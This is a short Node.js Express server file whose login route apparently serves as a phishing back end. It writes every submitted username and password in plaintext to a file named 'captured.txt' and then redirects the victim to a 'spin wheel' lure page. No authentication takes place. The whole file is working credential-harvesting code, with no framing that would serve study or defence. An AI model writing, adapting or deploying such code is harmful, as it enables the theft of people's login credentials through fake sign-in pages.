const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

const app = express();
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

app.post('/login', (req, res) => {
    const { username, password } = req.body;
    fs.appendFileSync('captured.txt', `Username: ${username}, Password: ${password}\n`);
    res.redirect('/spin.html'); // redirect to spin wheel page
});

app.listen(3000, () => {
    console.log('Server running at http://localhost:3000');
});
